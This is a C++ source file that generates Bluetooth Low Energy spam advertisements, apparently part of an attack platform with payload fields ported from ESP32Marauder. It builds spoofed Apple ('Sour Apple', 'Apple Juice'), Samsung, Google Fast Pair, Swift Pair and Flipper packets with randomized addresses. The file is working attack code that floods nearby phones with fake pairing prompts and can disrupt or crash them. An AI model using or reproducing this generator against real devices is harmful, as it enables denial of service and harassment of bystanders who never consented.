// SPDX-License-Identifier: AGPL-3.0-only
#include "ble_attack_payload.h"

#include <algorithm>
#include <array>
#include <stdexcept>

namespace platform::ble_attack {
// Payload fields are ported from ESP32Marauder WiFiScan::GetUniversalAdvertisementData
// at source tree 1b2d8c28455c87ce6a445114c1e3542341bc6fe6.
namespace {
constexpr std::array<std::uint8_t, 17> kSamsungModels{
    0x1a, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0b, 0x0c,
    0x11, 0x12, 0x14, 0x16, 0x17, 0x1c, 0x1d, 0x20};
constexpr std::array<std::uint8_t, 9> kAppleActions{
    0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
constexpr std::array<std::uint16_t, 15> kAppleDevices{
    0x0220, 0x0f20, 0x1320, 0x1420, 0x0e20, 0x0a20, 0x0055, 0x0c20,
    0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
}

Generator::Generator(std::uint64_t seed) : state_(seed ? seed : 0x9e3779b97f4a7c15ULL) {}

std::uint32_t Generator::bounded(std::uint32_t upper) {
    state_ ^= state_ >> 12;
    state_ ^= state_ << 25;
    state_ ^= state_ >> 27;
    const auto value = state_ * 0x2545f4914f6cdd1dULL;
    return upper ? static_cast<std::uint32_t>(value % upper) : 0;
}

std::uint8_t Generator::byte() { return static_cast<std::uint8_t>(bounded(255)); }

std::string_view Generator::random_name(std::array<char, 11>& storage, std::size_t max_length) {
    static constexpr char characters[] =
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    const auto length = std::max<std::size_t>(1, bounded(static_cast<std::uint32_t>(max_length)) + 1);
    for (std::size_t i = 0; i < length; ++i) storage[i] = characters[bounded(sizeof(characters) - 1)];
    return {storage.data(), length};
}

Advertisement Generator::next(Kind kind) {
    Advertisement result;
    result.random_address[0] = 0x02; // locally administered, unicast
    for (std::size_t i = 1; i < result.random_address.size(); ++i) result.random_address[i] = byte();
    auto& data = result.data;
    switch (kind) {
        case Kind::SwiftPair: {
            std::array<char, 11> name{};
            const auto shown = random_name(name, 10);
            data.reserve(7 + shown.size());
            data.push_back(static_cast<std::uint8_t>(6 + shown.size()));
            data.insert(data.end(), {0xff, 0x06, 0x00, 0x03, 0x00, 0x80});
            data.insert(data.end(), shown.begin(), shown.end());
            break;
        }
        case Kind::SourApple:
        case Kind::AppleJuice:
            if (bounded(10) != 0) {
                data = {0x0a, 0xff, 0x4c, 0x00, 0x0f, 0x05, 0xc0,
                        kAppleActions[bounded(kAppleActions.size())], byte(), byte(), byte()};
            } else {
                const auto model = kAppleDevices[bounded(kAppleDevices.size())];
                data = {0x14, 0xff, 0x4c, 0x00, 0x07, 0x0f, 0x00,
                        static_cast<std::uint8_t>(model >> 8), static_cast<std::uint8_t>(model),
                        0xac, 0x90, 0x85, 0x75, 0x94, 0x65,
                        byte(), byte(), byte(), byte(), byte(), 0x00};
            }
            break;
        case Kind::Samsung:
            data = {0x0e, 0xff, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
                    0x01, 0x01, 0xff, 0x00, 0x00, 0x43,
                    kSamsungModels[bounded(kSamsungModels.size())]};
            break;
        case Kind::GoogleFastPair:
            data = {0x03, 0x03, 0x2c, 0xfe, 0x06, 0x16, 0x2c, 0xfe,
                    0x00, 0xb7, 0x27, 0x02, 0x0a,
                    static_cast<std::uint8_t>(static_cast<int>(bounded(120)) - 100)};
            break;
        case Kind::Flipper: {
            std::array<char, 5> name{};
            name[0] = static_cast<char>('A' + bounded(26));
            for (std::size_t i = 1; i < name.size(); ++i) {
                name[i] = static_cast<char>('a' + bounded(26));
            }
            data = {0x02, 0x01, 0x06, 0x06, 0x09};
            data.insert(data.end(), name.begin(), name.end());
            data.insert(data.end(), {0x03, 0x02, static_cast<std::uint8_t>(0x81 + bounded(3)), 0x30,
                                     0x02, 0x0a, 0x00, 0x09, 0xff, 0xba, 0x0f,
                                     0x4c, 0x75, 0x67, 0x26, 0xe1, 0x80});
            break;
        }
    }
    if (!valid_advertisement(data)) throw std::logic_error("invalid BLE advertisement generated");
    return result;
}

const char* label(Kind kind) {
    switch (kind) {
        case Kind::SwiftPair: return "Swift Pair";
        case Kind::SourApple: return "Sour Apple";
        case Kind::AppleJuice: return "Apple Juice";
        case Kind::Samsung: return "Samsung";
        case Kind::GoogleFastPair: return "Google Fast Pair";
        case Kind::Flipper: return "Flipper";
    }
    return "Unknown";
}

bool valid_advertisement(const std::vector<std::uint8_t>& data) {
    if (data.empty() || data.size() > 31) return false;
    std::size_t offset = 0;
    while (offset < data.size()) {
        const auto field = static_cast<std::size_t>(data[offset]);
        if (!field || offset + field + 1 > data.size()) return false;
        offset += field + 1;
    }
    return offset == data.size();
}

bool valid_session_request(const SessionRequest& request) {
    switch (request.kind) {
        case Kind::SwiftPair:
        case Kind::SourApple:
        case Kind::AppleJuice:
        case Kind::Samsung:
        case Kind::GoogleFastPair:
        case Kind::Flipper:
            break;
        default:
            return false;
    }
    return request.seconds > 0 && request.seconds <= kMaxSessionSeconds &&
           request.rotations > 0 && request.rotations <= kMaxSessionRotations &&
           request.interval_ms >= kMinRotationIntervalMs;
}

} // namespace platform::ble_attack
